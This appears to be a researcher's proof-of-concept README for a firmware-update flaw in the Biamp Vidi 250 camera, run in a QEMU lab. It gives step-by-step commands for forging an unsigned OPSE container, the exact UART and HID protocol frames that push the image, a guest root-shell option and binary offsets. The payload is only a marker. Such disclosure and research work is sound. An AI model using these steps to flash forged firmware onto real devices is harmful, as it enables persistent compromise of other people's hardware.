# B08-17 — Biamp Vidi 250 v1.4.0: unauthenticated, unsigned firmware update (PoC)

Everything below was run on the Tsinghua server with the iotverify conda env (`~/.conda/envs/iotverify/bin`:
`unsquashfs`, `jefferson`, python 3.11) and the Debian armmp kernel in `~/datasets/kernels/arm_virt`.
Scratch directories are only ever read; the vendor `.bin` is never modified.

| File | Purpose |
|---|---|
| `unpack.sh` | split the `OPSE` container and extract `rootfs/`, `miservice/` (= `/config`), `customer/` (JFFS2) into a work dir |
| `opse.py` | `verify` the per-sub-image additive checksum of a container / `build` a new container from arbitrary files |
| `ks_poc.py` | host side of the attack: speaks the 64-byte KS-protocol frames (UART socket) and HID reports (HID socket) |
| `lab_start.sh` | rdinit hook for the VM: loads virtio modules, links `/dev/ttyS3` and `/dev/hidg0` to two PCI serial ports, then `exec /sbin/init` |
| `run_emu.py` | builds the initramfs from the vendor partitions, boots `qemu-system-arm -M virt`, runs `ks_poc.py`, collects logs |
| `sample_forged_image.bin` | the forged container used in the evidence run (2404 bytes, SHA-256 `f2db22d7…74a61`) |

## 1. Unpack and forge

```sh
FW=biamp_fw_vidi-250_conferencing_camera_v1-4-0_feb24.bin
bash poc/unpack.sh "$FW" _work/fw                 # -> _work/fw/{rootfs,miservice,customer}
python3 poc/opse.py verify "$FW"                  # vendor checksums (key-less; see report note 4)
python3 - <<'EOF'
line = b'B08-17 POC *UNSIGNED* FIRMWARE IMAGE - ACCEPTED WITHOUT ANY SIGNATURE OR PASSWORD\n'
open('_work/payload.bin', 'wb').write((line.ljust(72, b' ')[:72]) * 32)     # 2304-byte marker, no 0x0a byte
EOF
python3 poc/opse.py build _work/forged.bin u-boot _work/payload.bin        # == poc/sample_forged_image.bin
```

`opse.py build` constructs a minimal 0x30-byte `OPSE` header (`OPSE`, swver 100, model `KU19080`, type 1, `num`) and appends
`{idx, size, name[40], data, checksum}`; the only integrity value is the one's-complement 16-bit word sum that
`/customer/ipcamera` computes at `0x199b50`. Any file can be given with any partition name (`u-boot`, `uImage`, …).

## 2. Emulate and run the PoC

```sh
~/.conda/envs/iotverify/bin/python poc/run_emu.py --work _work/fw --out _work/run --image _work/forged.bin --boot-wait 45
```

The VM boots the unmodified vendor init chain; after `--boot-wait` seconds `ks_poc.py` sends

1. `AA BB CC 20 06 …` (GetSoftVer) — reply `20 07 … "V100-20240123-164422"`;
2. `AA BB CC 22 00 04 <BE32 size>` — device: `recv buf_size=<n>`, reply `22 01 01 00` (OK);
3. HID reports `BB 00 <510 image bytes>` (padded to 512, plus a line delimiter for the emulated link);
4. `AA BB CC 22 02 01 <8-bit sum of the image>` — device: `->start to update!`, reply `22 03 01 00` (OK).

Device-side output is in `<out>/console.log`, the protocol transcript in `<out>/poc.log`. Expected:

```
recv buf_size=2550
->start to update!
DEVManagerUpgrade ret=0
img part name u-boot
upgrade start
img:2304 u-boot
Could not open mtd device: /dev/mtd0      <- no SPI-NOR in the emulator; on hardware this is the flash write
   upgrade failed
```

Options: `--size-only` (frames only, empty RAM buffer), `--phase query` via `--query-only`, `--shell-cmd '<cmd>'`
(root shell in the guest through the vendor `telnetd -l sh`, run before the PoC), `--mid-shell-cmd '<cmd>'`
(run between the HID upload and the final frame — used to dump the upgrade state struct at `0x660158` with
`dd if=/proc/$(pidof ipcamera)/mem …`), `--hold <s>` (keep the VM up after the PoC).

## 3. Notes on the emulation

- Kernel is Debian `vmlinuz-6.1.0-50-armmp` (`-M virt,highmem=off -cpu cortex-a15 -accel tcg`); the vendor 4.9.84
  SigmaStar modules cannot be loaded, so there is no video pipeline and no MTD device.
- `/dev/ttyS3` (control UART opened by `KSDspInit`) and `/dev/hidg0` (USB HID gadget opened by `KSHidGadgetOpen`)
  are two PCI 16550 ports; `rcS` remounts `/dev`, hence the re-link loop in `lab_start.sh`.
- A tty has no report framing, so the HID port is put in canonical mode with all special characters disabled and one
  report is sent as one 513-byte "line": the application reads 512 bytes per `read()` and ignores the delimiter.
  The forged image must therefore not contain byte `0x0a` (asserted by `ks_poc.py`).
- One QEMU VM at a time; `run_emu.py` terminates its VM on exit (`pgrep -a qemu-system | grep B08-17` is empty).

## 4. Static side

`disasm.py` is the capstone listing used for the code screenshots (needs `capstone` and `pyelftools`, both in the
iotverify env), e.g. `~/.conda/envs/iotverify/bin/python poc/disasm.py _work/fw/customer/ipcamera range 0x1292d8 0x129404`
(`KSProtocalParse`), `range 0x12a03c 0x12a170` (`UpgradeGetFileCompleteCommandHandle`),
`range 0x199f4c 0x19a094` (`UpgradeStart` sub-image loop), `range 0xfd6a0 0xfdcc0` (`CheckUpgradeHead`).
The dispatch table of the KS protocol is 92 x 8 bytes at `0x5e0e80`: `{u8 type; u8 cmd; u16 pad; u32 handler}`.
